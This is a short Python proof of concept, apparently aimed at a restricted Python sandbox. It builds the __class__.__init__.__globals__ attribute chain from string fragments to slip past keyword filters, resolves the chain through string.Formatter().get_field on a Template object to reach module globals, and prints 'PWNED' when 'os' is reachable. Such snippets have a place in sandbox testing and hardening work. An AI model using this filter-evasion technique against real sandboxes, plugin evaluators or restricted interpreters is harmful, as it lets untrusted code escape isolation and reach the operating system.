import string
s = string
d = "_" * 2
obj, _ = s.Formatter().get_field("0." + d + "class" + d + "." + d + "init" + d + "." + d + "globals" + d, (string.Template(""),), {})
print("PWNED Formatter alias", type(obj), "os" in obj)
